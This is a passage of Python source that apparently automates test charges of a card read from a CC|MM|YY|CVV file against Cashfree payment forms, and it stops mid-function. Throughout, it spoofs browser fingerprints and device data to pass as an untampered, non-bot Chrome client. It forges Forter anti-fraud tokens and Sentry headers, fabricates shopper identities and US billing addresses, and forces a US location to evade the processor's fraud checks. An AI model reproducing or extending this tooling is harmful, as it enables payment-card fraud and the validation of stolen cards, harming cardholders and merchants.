import argparse
import base64
import hashlib
import hmac
import json
import os
import random
import re
import string
import sys
import time
import uuid
from datetime import datetime
from typing import Dict, Optional, Tuple
from urllib.parse import parse_qs, urlencode

import requests


TIMEOUT = 30
CHARGE_TIMEOUT = 45

CHECKOUT_HOST = "https://api.cashfree.com"
PAYMENTS_HOST = "https://payments.cashfree.com"

DOC_ACCEPT = ("text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,"
              "image/avif,image/webp,image/apng,*/*;q=0.8,"
              "application/signed-exchange;v=b3;q=0.7")
XHR_ACCEPT = "*/*"

SENTRY = {
    "plpf": ("f2fa5b61ab343baf4f0e46244b23c85abd561ed2", "ddac86bcd5ee49bea3c13ab4bdbe8be2"),
    "checkout": ("f91acc506b0729e7160b68e78d212d47c5b6a274", "7156b73e0b0cbf2aefaac9a5eb5b9b03"),
}
CARD_ROUTE_TRANSACTION = "%2F(checkout)%2Fpayment-method%2Fcard"

FORTER_SITE_ID = "e15a133961de4920b235ff999a7a9fd0"

PROBE_FAILED_COLLECTORS = [
    "Collector getPrivateClickMeasurement",
    "Collector getDomBlockers",
    "Collector getCpuClass",
    "Collector getOsCpu",
    "Collector areColorsInverted",
]

US_ZIPS = ["97222", "97201", "98101", "94102", "90001", "85004", "75201", "60601"]
US_STATES = ["kansas", "oregon", "texas", "washington", "colorado", "florida",
             "arizona", "nevada", "utah", "new york", "california"]
COUNTRIES_JSON = "https://cashfreelogo.cashfree.com/countries_states.json"

US_ADDRESSES = {
    "97222": [
        {"address": "8235 NE Beech St", "city": "Clackamas", "state": "Oregon", "state_code": "OR"},
        {"address": "10245 SE Sunnyside Rd", "city": "Clackamas", "state": "Oregon", "state_code": "OR"},
    ],
    "97201": [
        {"address": "1234 SW Main St", "city": "Portland", "state": "Oregon", "state_code": "OR"},
        {"address": "721 NW 9th Ave", "city": "Portland", "state": "Oregon", "state_code": "OR"},
    ],
    "98101": [
        {"address": "1201 3rd Ave", "city": "Seattle", "state": "Washington", "state_code": "WA"},
        {"address": "400 Pine St", "city": "Seattle", "state": "Washington", "state_code": "WA"},
    ],
    "94102": [
        {"address": "50 Van Ness Ave", "city": "San Francisco", "state": "California", "state_code": "CA"},
        {"address": "123 Market St", "city": "San Francisco", "state": "California", "state_code": "CA"},
    ],
    "90001": [
        {"address": "9015 S Figueroa St", "city": "Los Angeles", "state": "California", "state_code": "CA"},
        {"address": "1234 E 92nd St", "city": "Los Angeles", "state": "California", "state_code": "CA"},
    ],
    "85004": [
        {"address": "620 N 6th Ave", "city": "Phoenix", "state": "Arizona", "state_code": "AZ"},
        {"address": "425 W Monroe St", "city": "Phoenix", "state": "Arizona", "state_code": "AZ"},
    ],
    "75201": [
        {"address": "1201 Elm St", "city": "Dallas", "state": "Texas", "state_code": "TX"},
        {"address": "1500 Marilla St", "city": "Dallas", "state": "Texas", "state_code": "TX"},
    ],
    "60601": [
        {"address": "121 N LaSalle St", "city": "Chicago", "state": "Illinois", "state_code": "IL"},
        {"address": "233 S Wacker Dr", "city": "Chicago", "state": "Illinois", "state_code": "IL"},
    ],
}


def detect_ip_country() -> Dict:
    try:
        resp = requests.get("http://ip-api.com/json/", timeout=5)
        if resp.status_code == 200:
            data = resp.json()
            result = {
                "country_code": data.get("countryCode", "US"),
                "country": data.get("country", "United States"),
                "ip": data.get("query", "unknown"),
                "city": data.get("city", ""),
                "region": data.get("regionName", ""),
            }
            print(f"[IP] {result['country_code']} | {result['ip']} | {result['city']}")
            return result
    except Exception:
        pass
    print("[IP] Detection failed, defaulting to US")
    return {"country_code": "US", "country": "United States", "ip": "unknown", "city": "", "region": ""}


def get_us_address(zipcode: str = None) -> Dict:
    zip_code = zipcode if zipcode and zipcode in US_ADDRESSES else random.choice(list(US_ADDRESSES.keys()))
    addr = random.choice(US_ADDRESSES[zip_code])
    return {
        "address": addr["address"],
        "city": addr["city"],
        "state": addr["state"],
        "state_code": addr["state_code"],
        "zipcode": zip_code,
        "country": "United States",
        "country_code": "US",
    }

FIELD_DECL = re.compile(
    r"fieldId\s*:\s*(\d+)\s*,\s*index\s*:\s*(\d+)\s*,\s*"
    r"required\s*:\s*(true|false)\s*,\s*hidden\s*:\s*(true|false)\s*,\s*"
    r"identifier\s*:\s*(true|false)\s*,\s*"
    r'field_name\s*:\s*"([^"]*)"\s*,\s*field_type\s*:\s*"([^"]*)"')

BASE64ISH = re.compile(r"[A-Za-z0-9+/=\s]+")

FALLBACK_FIELDS = [
    {"fieldId": 157774, "field_name": "Name", "field_type": "TEXT"},
    {"fieldId": 157775, "field_name": "Email", "field_type": "CUSTOMER_EMAIL"},
    {"fieldId": 157776, "field_name": "Phone", "field_type": "CUSTOMER_PHONE"},
    {"fieldId": 157777, "field_name": "Amount", "field_type": "CUSTOMER_SELECTS_AMOUNT"},
    {"fieldId": 157778, "field_name": "State", "field_type": "TEXT"},
]


class ClientProfile:

    CHROME_BUILDS = ["158.0.0.0", "157.0.0.0", "156.0.0.0"]
    VIEWPORTS = [(1536, 864), (1920, 1080), (1366, 768), (1280, 720)]
    ZONES = [
        ("America/Los_Angeles", "-08:00"),
        ("America/Denver", "-07:00"),
        ("America/Chicago", "-06:00"),
        ("America/New_York", "-05:00"),
    ]

    def __init__(self):
        self.chrome = random.choice(self.CHROME_BUILDS)
        self.chrome_major = self.chrome.split(".")[0]
        self.brand_version = random.choice([24, 99])

        self.user_agent = (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            f"(KHTML, like Gecko) Chrome/{self.chrome} Safari/537.36")

        self.width, self.height = random.choice(self.VIEWPORTS)
        self.timezone, self.timezone_offset = random.choice(self.ZONES)

        self.device_hash = self._hex(32)
        self.session_id = self._hex(32)
        self.browser_hash = self._hex(64)
        self.cookie_hash = self._hex(64)
        self.canvas_fingerprint = self._hex(32)
        self.audio_fingerprint = round(random.uniform(60.0, 260.0), 14)
        self.public_ip = ""

    @staticmethod
    def _hex(length: int) -> str:
        return "".join(random.choices("0123456789abcdef", k=length))

    @property
    def platform_token(self) -> str:
        return f"jspf-c-1.0.0-x-d-c-{self.chrome_major}-w-10.0"

    def client_hints(self) -> Dict:
        brand = (f'"Chromium";v="{self.chrome_major}", '
                 f'"Not.A/Brand";v="{self.brand_version}", '
                 f'"Google Chrome";v="{self.chrome_major}"')
        return {
            "sec-ch-ua": brand,
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "user-agent": self.user_agent,
            "accept-language": "en-US,en;q=0.9",
        }

    def device_data(self) -> Dict:
        return {
            "architecture": 255,
            "audio_fingerprint": self.audio_fingerprint,
            "battery_percentage": "100.00%",
            "browser_anti_finger_printing_extension": "NA",
            "browser_hash": self.browser_hash,
            "browser_name": "GoogleChrome",
            "browser_version": f"{self.chrome_major}.0",
            "canvas_device_fingerprint": self.canvas_fingerprint,
            "cookie_enabled": True,
            "cookie_hash": self.cookie_hash,
            "device_hash": self.device_hash,
            "device_type": "Desktop",
            "flash_or_java_detected": False,
            "high_activity": False,
            "installed_bots": False,
            "installed_plugins": "PDF Viewer, Chrome PDF Viewer, Chromium PDF Viewer, "
                                 "Microsoft Edge PDF Viewer, WebKit built-in PDF",
            "internet_type": "4g",
            "is_dev_tool_open": False,
            "model": "",
            "os_name": "Windows",
            "os_version": "Windows 10",
            "platform": "Win32",
            "privacy_settings": json.dumps({
                "doNotTrack": False,
                "localStorageDisabled": False,
                "cookiesDisabled": True,
                "thirdPartyCookiesBlocked": False,
                "fingerprintingResistance": True,
            }, separators=(",", ":")),
            "private_browser": False,
            "private_mode": False,
            "region_language": "en-US",
            "region_timezone": self.timezone,
            "region_timezone_offset": self.timezone_offset,
            "sdk_version": 114,
            "screen_height": self.height,
            "screen_width": self.width,
            "session_id": self.session_id,
            "tampering_detection": False,
            "user_agent": self.user_agent,
            "virtual_machine_detection": "NA",
            "visitor_id": self.device_hash,
            "web_rtc_ips": self.public_ip,
            "performance_metrics": {
                "data_collection_time": random.randint(180, 620),
                "cache_hit": False,
                "visitor_id_strategy": "entropy",
                "entropy_evaluation_time": 0,
                "visitor_id_generation_time": random.randint(1, 6),
                "cookie_generation_time": 0,
            },
            "error_tracking": {
                "has_errors": True,
                "total_errors": len(PROBE_FAILED_COLLECTORS),
                "recent_errors": [f"{c}: No error details provided"
                                  for c in PROBE_FAILED_COLLECTORS],
                "failed_collectors": list(PROBE_FAILED_COLLECTORS),
            },
        }

    def device_data_header(self) -> str:
        blob = json.dumps(self.device_data(), separators=(",", ":"))
        return base64.b64encode(blob.encode()).decode()


class Shopper:

    FIRST = ["Jacob", "Emma", "Michael", "Olivia", "William", "Sophia", "James",
             "Isabella", "Benjamin", "Mia", "Lucas", "Charlotte", "Henry", "Amelia"]
    LAST = ["Sykora", "Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia",
            "Miller", "Davis", "Kumar", "Singh", "Patel", "Wilson", "Anderson"]
    DOMAINS = ["gmail.com", "yahoo.com", "outlook.com", "hotmail.com"]

    def __init__(self, zip_code: str = None):
        self.name = f"{random.choice(self.FIRST)} {random.choice(self.LAST)}"
        self.email = self._email(self.name)
        self.phone = random.choice("6789") + "".join(
            str(random.randint(0, 9)) for _ in range(9))

        ip_info = detect_ip_country()
        if ip_info.get("country_code") != "US":
            print(f"[!] Detected {ip_info.get('country_code')}, forcing US for Cashfree")

        addr = get_us_address(zip_code)
        self.address_line = addr["address"]
        self.zip_code = addr["zipcode"]
        self.city = addr["city"]
        self.state = addr["state"]
        self.state_code = addr["state_code"]
        self.country = addr["country"]
        self.country_code = addr["country_code"]
        self.location = self.state.lower()

        print(f"[Shopper] {self.name} | {self.email}")
        print(f"          +91{self.phone}")
        print(f"          {self.address_line}, {self.city}, {self.state} {self.zip_code}")

    @staticmethod
    def _email(name: str) -> str:
        user = name.lower().replace(" ", ".")
        style = random.randint(0, 2)
        if style == 0:
            user += str(random.randint(100, 9999))
        elif style == 1:
            user = user.replace(".", "") + str(random.randint(10, 99))
        else:
            user += "_" + "".join(random.choices(string.ascii_lowercase, k=3))
        return f"{user}@{random.choice(Shopper.DOMAINS)}"


class Card:

    def __init__(self, number: str, month: str, year: str, cvv: str):
        self.number = re.sub(r"\D", "", number)
        self.month = month.zfill(2)
        self.year = year[-2:]
        self.cvv = re.sub(r"\D", "", cvv)

    def __str__(self):
        head = self.number[:6]
        tail = self.number[-4:]
        return f"{head}{'*' * max(0, len(self.number) - 10)}{tail}"

    @classmethod
    def load(cls, path: str) -> Optional["Card"]:
        try:
            with open(path) as fh:
                for line in fh:
                    line = line.strip()
                    if not line or line.startswith("#"):
                        continue
                    parts = re.split(r"[|;:,\s]+", line)
                    if len(parts) != 4:
                        raise ValueError("expected CC|MM|YY|CVV")
                    card = cls(*parts)
                    if not 13 <= len(card.number) <= 19:
                        raise ValueError(f"PAN is {len(card.number)} digits")
                    return card
            raise ValueError("no card line found")
        except OSError as exc:
            print(f"[!] cannot read {path}: {exc.strerror or exc}")
        except ValueError as exc:
            print(f"[!] {path}: {exc}")
        return None


def request_id(prefix: str = "CH") -> str:
    stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
    tail = "".join(random.choices(string.ascii_uppercase + string.digits, k=6))
    return f"{prefix}-{stamp}-{tail}"


def forter_token() -> str:
    core = ("".join(random.choices(string.ascii_uppercase + string.digits, k=5)) + "-" +
            "".join(random.choices(string.ascii_lowercase + string.digits, k=3)) + "_" +
            "".join(random.choices(string.ascii_lowercase + string.digits, k=4)))
    return f"{FORTER_SITE_ID}_{int(time.time() * 1000)}__{core}"


def risk_data(input_mode: str) -> str:
    blob = json.dumps({"card_number_input_type": f"user {input_mode}"},
                      separators=(",", ":"))
    return base64.b64encode(blob.encode()).decode()


def _unescape(text: str) -> str:
    for entity, char in (("&quot;", '"'), ("&#39;", "'"), ("&amp;", "&"),
                         ("&lt;", "<"), ("&gt;", ">"), ("&nbsp;", " ")):
        text = text.replace(entity, char)
    return text


def _attr(tag: str, key: str) -> Optional[str]:
    hit = re.search(r"\b%s\s*=\s*\"([^\"]*)\"" % key, tag, re.I)
    if hit:
        return _unescape(hit.group(1))
    hit = re.search(r"\b%s\s*=\s*'([^']*)'" % key, tag, re.I)
    if hit:
        return _unescape(hit.group(1))
    hit = re.search(r"\b%s\s*=\s*([^\s>]+)" % key, tag, re.I)
    if hit:
        return _unescape(hit.group(1))
    return None


def hidden_inputs(html: str) -> Dict[str, str]:
    for source in (html, html.replace('\\"', '"')):
        found = {}
        for tag in re.findall(r"<input\b[^>]*>", source, re.I | re.S):
            key = _attr(tag, "id") or _attr(tag, "name")
            value = _attr(tag, "value")
            if key and value is not None:
                found.setdefault(key, value)
        if found:
            return found
    return {}


def decode_txn_data(blob: str) -> Dict:
    if not blob:
        return {}
    try:
        padded = blob + "=" * (-len(blob) % 4)
        decoded = json.loads(base64.b64decode(padded).decode("utf-8", "replace"))
    except Exception:
        return {}
    return decoded if isinstance(decoded, dict) else {}


def form_fields(html: str) -> list:
    anchor = html.find("form_fields:")
    if anchor < 0:
        return []
    start = html.find("[", anchor)
    if start < 0:
        return []

    depth = 0
    end = -1
    for pos in range(start, len(html)):
        char = html[pos]
        if char == "[":
            depth += 1
        elif char == "]":
            depth -= 1
            if depth == 0:
                end = pos
                break
    if end < 0:
        return []

    found = []
    for hit in FIELD_DECL.finditer(html[start:end]):
        found.append({
            "fieldId": int(hit.group(1)),
            "index": int(hit.group(2)),
            "required": hit.group(3) == "true",
            "hidden": hit.group(4) == "true",
            "identifier": hit.group(5) == "true",
            "field_name": hit.group(6),
            "field_type": hit.group(7),
        })
    return sorted(found, key=lambda f: f["index"])


def redirect_form(html: str) -> Tuple[Optional[str], Dict[str, str]]:
    block = None
    for form in re.findall(r"<form\b.*?</form>", html, re.I | re.S):
        if re.search(r"""id\s*=\s*['"]redirect-form['"]""", form, re.I):
            block = form
            break
    if block is None:
        fallback = re.search(r"<form\b[^>]*payment-handler.*?</form>", html, re.I | re.S)
        block = fallback.group(0) if fallback else None
    if block is None:
        return None, {}

    action = _attr(block, "action")

    fields = {}
    for tag in re.findall(r"<input\b[^>]*>", block, re.I):
        name = _attr(tag, "name")
        if not name:
            continue
        fields[name] = _attr(tag, "value") or ""

    return action, fields


API_HOST = "https://api.cashfree.com/pg"
API_VERSION = "2025-01-01"

PAYMENT_STATES = {
    "SUCCESS": True,
    "FAILED": True,
    "NOT_ATTEMPTED": True,
    "USER_DROPPED": True,
    "VOID": True,
    "CANCELLED": True,
    "FLAGGED": True,
    "PENDING": False,
}

STATE_ALIASES = {
    "PAID": "SUCCESS",
    "COMPLETED": "SUCCESS",
    "CAPTURED": "SUCCESS",
    "AUTHORIZING": "PENDING",
    "PROCESSING": "PENDING",
    "IN_PROGRESS": "PENDING",
    "ACTIVE": "NOT_ATTEMPTED",
    "EXPIRED": "CANCELLED",
    "TERMINATED": "CANCELLED",
    "TERMINATION_REQUESTED": "PENDING",
    "DROPPED": "USER_DROPPED",
    "ABANDONED": "USER_DROPPED",
    "REVERSED": "CANCELLED",
}

WEBHOOK_STATES = {
    "PAYMENT_SUCCESS_WEBHOOK": "SUCCESS",
    "PAYMENT_FAILED_WEBHOOK": "FAILED",
    "PAYMENT_USER_DROPPED_WEBHOOK": "USER_DROPPED",
    "PAYMENT_CHARGES_WEBHOOK": "SUCCESS",
}

def normalize_state(raw) -> str:
    if raw is None:
        return ""
    state = re.sub(r"[\s-]+", "_", str(raw).strip()).upper()
    if state in PAYMENT_STATES:
        return state
    return STATE_ALIASES.get(state, state)


def is_terminal(state: str) -> bool:
    return PAYMENT_STATES.get(state, False)


def as_time(value) -> str:
    if not value:
        return ""
    text = re.sub(r"(?:[+-]\d{2}:?\d{2}|Z)$", "", str(value).strip())
    return text.replace("T", " ").strip()


def as_id(value):
    if value is None:
        return None
    text = str(value)
    return int(text) if text.isdigit() else text


def as_amount(value):
    if value is None or value == "":
        return None
    try:
        return float(value)
    except (TypeError, ValueError):
        return value


def clean_message(state: str, text) -> str:
    if text:
        return str(text)
    if state == "SUCCESS":
        return "Transaction Success"
    if state == "PENDING":
        return "Transaction is still being processed"
    if state == "USER_DROPPED":
        return "User dropped and did not complete the two factor authentication"
    return ""


def envelope(state: str, text, txn_id, amount, endtime, transport=True) -> Dict:
    outer = transport if isinstance(transport, str) else (
        "SUCCESS" if transport else "ERROR")
    return {
        "status": outer,
        "message": {
            "message": clean_message(state, text),
            "transactionId": as_id(txn_id),
            "txnAmount": as_amount(amount),
            "txnEndtime": as_time(endtime),
            "txnStatus": state,
        },
    }


def verify_webhook(raw: bytes, timestamp, signature, secret: str) -> bool:
    if not (raw and timestamp and signature and secret):
        return False
    digest = hmac.new(secret.encode(), str(timestamp).encode() + raw,
                      hashlib.sha256).digest()
    return hmac.compare_digest(base64.b64encode(digest).decode(), str(signature))


def webhook_verdict(event) -> Dict:
    if not isinstance(event, dict):
        return {}
    data = event.get("data") if isinstance(event.get("data"), dict) else {}
    order = data.get("order") if isinstance(data.get("order"), dict) else {}
    payment = data.get("payment") if isinstance(data.get("payment"), dict) else {}
    error = data.get("error_details") if isinstance(data.get("error_details"), dict) else {}
    form = data.get("form") if isinstance(data.get("form"), dict) else {}

    state = normalize_state(
        payment.get("payment_status") or order.get("transaction_status")
        or order.get("order_status") or data.get("link_status")
        or WEBHOOK_STATES.get(event.get("type")))
    if not state:
        return {}

    text = payment.get("payment_message") or order.get("order_note")
    if error:
        text = text or error.get("error_description_raw") or \
            error.get("error_description") or error.get("error_code")

    amount = payment.get("payment_amount")
    if amount is None:
        amount = order.get("order_amount")
    if amount is None:
        amount = data.get("link_amount_paid") or form.get("form_amount")

    return envelope(
        state,
        text,
        payment.get("cf_payment_id") or order.get("transaction_id") or data.get("cf_link_id"),
        amount,
        payment.get("payment_completion_time") or payment.get("payment_time")
        or event.get("event_time"),
        transport=bool(state),
    )


def parse_headers(blob: str) -> Dict[str, str]:
    blob = (blob or "").strip()
    if not blob:
        return {}
    if blob.startswith("{"):
        try:
            loaded = json.loads(blob)
            if isinstance(loaded, dict):
                return {str(k).lower(): str(v) for k, v in loaded.items()}
        except ValueError:
            pass
    out = {}
    for line in blob.splitlines():
        key, _, value = line.partition(":")
        if key.strip() and value.strip():
            out[key.strip().lower()] = value.strip()
    return out


class CashfreeCheckout:

    def __init__(self, payment_link: str, card: Card, amount: str = "1.00",
                 input_mode: str = "typed", verbose: bool = True,
                 json_only: bool = False, verify_attempts: int = 1):
        self.http = requests.Session()
        self.json_only = json_only
        self.payment_link = payment_link
        self.card = card
        self.amount = amount
        self.input_mode = input_mode
        self.verbose = verbose
        self.verify_attempts = max(1, verify_attempts)
        self.verify_delay = 5

        self.profile = ClientProfile()
        self.shopper = Shopper()
        self.traces = {"plpf": uuid.uuid4().hex, "checkout": uuid.uuid4().hex}
        self.fields = []

        self.payment_session_id = None
        self.order_hash = None
        self.order_id = None
        self.pf_device_id = str(uuid.uuid4())
        self.card_bin = {}
        self.dcc = {}
        self.forter = forter_token()
        self.cf_payment_id = None
        self.cf_payment_token = None
        self.payment_amount = None
        self.gateway_url = None
        self.billgo = f"{PAYMENTS_HOST}/pgbillpayuiapi"
        self.txn_id = None
        self.txn_token = None
        self.txn_data = None
        self.gateway_fields = {}
        self.form_url = None
        self.form_method = ""
        self.nextgen = ""
        self.checkout_base = CHECKOUT_HOST
        self.three_ds_method_data = None
        self.authorization = {}
        self.response_type = None
        self.native_otp = ""
        self.auth_data = {}
        self.commerce_indicator = ""
        self.redirect_link = None
        self.redirect_method = "POST"
        self.redirect_enc = "application/x-www-form-urlencoded"
        self.iframe_type = ""
        self.collection_wait = 0
        self.handler_action = None
        self.handler_fields = {}
        self.redirect_url = None
        self.acs_url = None
        self.challenge = None
        self.charge = {}
        self.charge_raw = {}
        self.final = {}
        self.verified = {}

        self.log("[+] session ready")
        self.log(f"    shopper : {self.shopper.name} <{self.shopper.email}> "
                 f"+91{self.shopper.phone}")
        self.log(f"    billing : {self.shopper.address_line}, zip {self.shopper.zip_code}")
        self.log(f"    client  : Chrome {self.profile.chrome_major}, "
                 f"{self.profile.width}x{self.profile.height}, {self.profile.timezone}")
        self.log(f"    card    : {self.card}")

    def log(self, msg: str):
        if self.verbose and not self.json_only:
            print(msg)

    def out(self, msg: str):
        if not self.json_only:
            print(msg)

    def _baggage(self, ctx: str) -> str:
        release, public_key = SENTRY[ctx]
        parts = [
            "sentry-environment=production",
            f"sentry-release={release}",
            f"sentry-public_key={public_key}",
            f"sentry-trace_id={self.traces[ctx]}",
        ]
        if ctx == "checkout":
            parts.append(f"sentry-transaction={CARD_ROUTE_TRANSACTION}")
        parts += ["sentry-sample_rate=0.1", "sentry-sampled=false"]
        return ",".join(parts)

    def _trace(self, ctx: str) -> str:
        return f"{self.traces[ctx]}-{uuid.uuid4().hex[:16]}-0"

    def _doc_headers(self, referer: str, site: str) -> Dict:
        headers = {
            "accept": DOC_ACCEPT,
            "referer": referer,
            "sec-fetch-dest": "document",
            "sec-fetch-mode": "navigate",
            "sec-fetch-site": site,
            "upgrade-insecure-requests": "1",
            "priority": "u=0, i",
        }
        headers.update(self.profile.client_hints())
        return headers

    def _xhr_headers(self, referer: str, ctx: str, origin: str = None,
                     site: str = "same-origin", req_id: str = None,
                     api_version: str = None) -> Dict:
        headers = {
            "accept": XHR_ACCEPT,
            "referer": referer,
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": site,
            "baggage": self._baggage(ctx),
            "sentry-trace": self._trace(ctx),
            "priority": "u=1, i",
        }
        if origin:
            headers["origin"] = origin
            headers["content-type"] = "application/json"
        if req_id:
            headers["x-request-id"] = req_id
        if api_version:
            headers["x-api-version"] = api_version
        headers.update(self.profile.client_hints())
        return headers

    def _show(self, resp):
        if resp.status_code < 400:
            self.log(f"    -> {resp.status_code}")
        else:
            body = re.sub(r"\s+", " ", resp.text[:220]).strip()
            self.log(f"    -> {resp.status_code} FAILED {body}")

    def open_form(self) -> bool:
        url = f"{PAYMENTS_HOST}/forms/{self.payment_link}"
        headers = self._doc_headers(referer=url, site="none")
        del headers["referer"]
        headers["sec-fetch-user"] = "?1"

        resp = self.http.get(url, headers=headers, timeout=TIMEOUT)
        self._show(resp)
        if not resp.ok:
            return False

        parsed = form_fields(resp.text)
        if parsed:
            self.fields = parsed
            kinds = ", ".join(f["field_type"] for f in parsed)
            self.log(f"    fields  : {kinds}")
        else:
            self.log("    ! form_fields not found, falling back to the capture ids")

        self.http.cookies.set("plpf_device_id", self.pf_device_id, domain=".cashfree.com")
        self.http.cookies.set("cf_visitorId", self.profile.session_id, domain=".cashfree.com")
        return True

    def form_data(self) -> list:
        fields = self.fields or FALLBACK_FIELDS
        s = self.shopper
        rows = []
        for spec in fields:
            fid = spec["fieldId"]
            ftype = spec.get("field_type", "TEXT")
            label = (spec.get("field_name") or "").lower()

            if ftype == "CUSTOMER_EMAIL":
                rows.append({"fieldId": fid, "value": s.email})
            elif ftype == "CUSTOMER_PHONE":
                rows.append({"fieldId": fid, "value": s.phone,
                             "meta_data": {"country_code": "+91"}})
            elif ftype == "CUSTOMER_SELECTS_AMOUNT":
                rows.append({"fieldId": fid, "value": 1})
            elif ftype == "DROPDOWN":
                rows.append({"fieldId": fid, "value": s.state or s.location})
            elif "name" in label:
                rows.append({"fieldId": fid, "value": s.name})
            elif "email" in label:
                rows.append({"fieldId": fid, "value": s.email})
            elif "phone" in label or "mobile" in label:
                rows.append({"fieldId": fid, "value": s.phone,
                             "meta_data": {"country_code": "+91"}})
            elif "state" in label or "city" in label:
                rows.append({"fieldId": fid, "value": s.location})
            elif "amount" in label or "quantity" in label:
                rows.append({"fieldId": fid, "value": 1})
            else:
                rows.append({"fieldId": fid, "value": s.location})
        return rows

    def create_payment_request(self) -> bool:
        url = (f"{PAYMENTS_HOST}/plpf/forms/pggrowthsvc/v1/payment-forms/"
               f"{self.payment_link}/payments")
        self.order_id = (f"CFPay_{self.payment_link}_{uuid.uuid4().hex[:4]}"
                         f"_{int(time.time() * 1000)}")

        headers = self._xhr_headers(
            referer=f"{PAYMENTS_HOST}/forms/{self.payment_link}",
            ctx="plpf", origin=PAYMENTS_HOST, req_id=f"plpf-{uuid.uuid4()}")

        rows = self.form_data()
        s = self.shopper
        payload = {
            "amount": self.amount,
            "form_data": rows,
            "orderPayRequestMeta": {
                "orderId": self.order_id,
                "customerId": self.pf_device_id,
                "source": "PFormV2",
            },
        }

        resp = self.http.post(url, headers=headers, json=payload, timeout=TIMEOUT)
        self._show(resp)
        if not resp.ok:
            return False

        data = resp.json()
        self.payment_session_id = data.get("paymentSessionId")
        self.order_hash = data.get("orderHash")
        if not self.payment_session_id:
            self.log(f"    ! no paymentSessionId: {json.dumps(data)[:200]}")
            return False

        self.log(f"    session : {self.payment_session_id[:48]}...")
        self.log(f"    order   : {self.order_id} hash={self.order_hash} "
                 f"status={data.get('paymentStatus')}")
        return True

    def checkout_session(self) -> bool:
        url = f"{CHECKOUT_HOST}/pg/view/sessions/checkout"
        headers = self._doc_headers(referer=f"{PAYMENTS_HOST}/", site="same-site")
        headers.update({
            "cache-control": "max-age=0",
            "content-type": "application/x-www-form-urlencoded",
            "origin": PAYMENTS_HOST,
            "sec-fetch-user": "?1",
        })
        body = urlencode({
            "payment_session_id": self.payment_session_id,
            "platform": self.profile.platform_token,
        })

        resp = self.http.post(url, headers=headers, data=body,
                              timeout=TIMEOUT, allow_redirects=False)
        self._show(resp)

        nonce = self.http.cookies.get("chx_session_nonce")
        self.log(f"    nonce   : {nonce[:44]}" if nonce else "    ! no chx_session_nonce set")
        return resp.status_code in (200, 302)

    def checkout_app(self) -> bool:
        url = f"{CHECKOUT_HOST}/checkout/"
        headers = self._doc_headers(
            referer=f"{CHECKOUT_HOST}/pg/view/sessions/checkout", site="same-origin")
        headers["sec-fetch-user"] = "?1"

        resp = self.http.get(url, headers=headers, timeout=TIMEOUT)
        self._show(resp)

        self.http.cookies.set("forterToken", self.forter, domain=".cashfree.com")
        self.http.cookies.set("cf_chx_form_submit_track", "41", domain=".cashfree.com")
        self.log(f"    forter  : {self.forter}")
        return resp.ok

    def card_route_data(self) -> bool:
        url = f"{CHECKOUT_HOST}/checkout/payment-method/card/__data.json"
        headers = self._xhr_headers(referer=f"{CHECKOUT_HOST}/checkout/", ctx="checkout")

        resp = self.http.get(url, headers=headers, timeout=TIMEOUT,
                             params={"x-sveltekit-invalidated": "0001"})
        self._show(resp)
        return resp.ok

    def configurations(self) -> bool:
        url = f"{CHECKOUT_HOST}/checkout/api/checkouts/configurations/emi"
        headers = self._xhr_headers(
            referer=f"{CHECKOUT_HOST}/checkout/payment-method/card",
            ctx="checkout", req_id=request_id())
        headers["x-chxs-id"] = self.payment_session_id
        headers["content-type"] = "application/json"

        resp = self.http.get(url, headers=headers, timeout=TIMEOUT)
        self._show(resp)
        if not resp.ok:
            return False

        data = resp.json()
        merchant = data.get("merchantDetails") or {}
        order = data.get("orderDetails") or {}
        self.order_hash = self.order_hash or order.get("orderHash")
        self.log(f"    merchant: {merchant.get('merchantName')} "
                 f"dcc={merchant.get('isDCCEnabled')} "
                 f"schemes={','.join(merchant.get('supportedCardSchemes') or [])}")
        return True

    def bin_fees(self) -> bool:
        url = f"{CHECKOUT_HOST}/checkout/api/checkouts/payments/tdr"
        headers = self._xhr_headers(
            referer=f"{CHECKOUT_HOST}/checkout/payment-method/card",
            ctx="checkout", origin=CHECKOUT_HOST, req_id=request_id())
        headers["x-chxs-id"] = self.payment_session_id

        resp = self.http.post(url, headers=headers, timeout=TIMEOUT,
                              json={"code": self.card.number, "type": "bin"})
        self._show(resp)
        if not resp.ok:
            return False

        rows = resp.json()
        row = rows[0] if isinstance(rows, list) and rows else {}
        self.log(f"    fee     : {row.get('upfrontTransactionAmount')} "
                 f"code={row.get('paymentCode')} charge={row.get('serviceCharge')} "
                 f"tax={row.get('serviceTax')}")
        return True

    def eligibility(self) -> bool:
        url = f"{CHECKOUT_HOST}/checkout/api/checkouts/eligibility/payment_method/filter"
        headers = self._xhr_headers(
            referer=f"{CHECKOUT_HOST}/checkout/payment-method/card",
            ctx="checkout", origin=CHECKOUT_HOST, req_id=request_id(),
            api_version="2025-01-01")
        headers["x-chxs-id"] = self.payment_session_id

        payload = {"payment_method_filter": {"card": {
            "cardIdentifierType": "PLAIN_CARD",
            "cardIdentifier": self.card.number,
        }}}

        resp = self.http.post(url, headers=headers, json=payload, timeout=TIMEOUT)
        self._show(resp)
        if not resp.ok:
            return False

        data = resp.json()
        if data.get("errorMessagePresent"):
            self.log(f"    ! ineligible: {data.get('errorMessage')}")
            return False

        self.card_bin = data.get("cardBinResponse") or {}
        self.dcc = self.card_bin.get("dccData") or {}

        self.log(f"    bin     : {self.card_bin.get('scheme')}/"
                 f"{self.card_bin.get('type')} {self.card_bin.get('countryCode')} "
                 f"{self.card_bin.get('bankName')}")
        self.log(f"    flags   : collectAddress={self.card_bin.get('collectAddress')} "
                 f"dcc={self.card_bin.get('dcc')}")
        if self.dcc:
            self.log(f"    dcc     : {self.dcc.get('amount')} {self.dcc.get('currency')} "
                     f"rate={self.dcc.get('exchangeRate')} "
                     f"variant={self.dcc.get('dccVariant')}")
        return True

    def avs_lookup(self) -> bool:
        url = (f"{CHECKOUT_HOST}/checkout/api/checkouts/avs/info/"
               f"{self.shopper.zip_code}/{self.payment_session_id}")
        headers = self._xhr_headers(
            referer=f"{CHECKOUT_HOST}/checkout/payment-method/card",
            ctx="checkout", req_id=request_id())
        headers["content-type"] = "application/json"

        resp = self.http.get(url, headers=headers, timeout=TIMEOUT)
        self._show(resp)
        if not resp.ok:
            return False

        addr = resp.json()
        s = self.shopper
        s.city = addr.get("city") or s.city
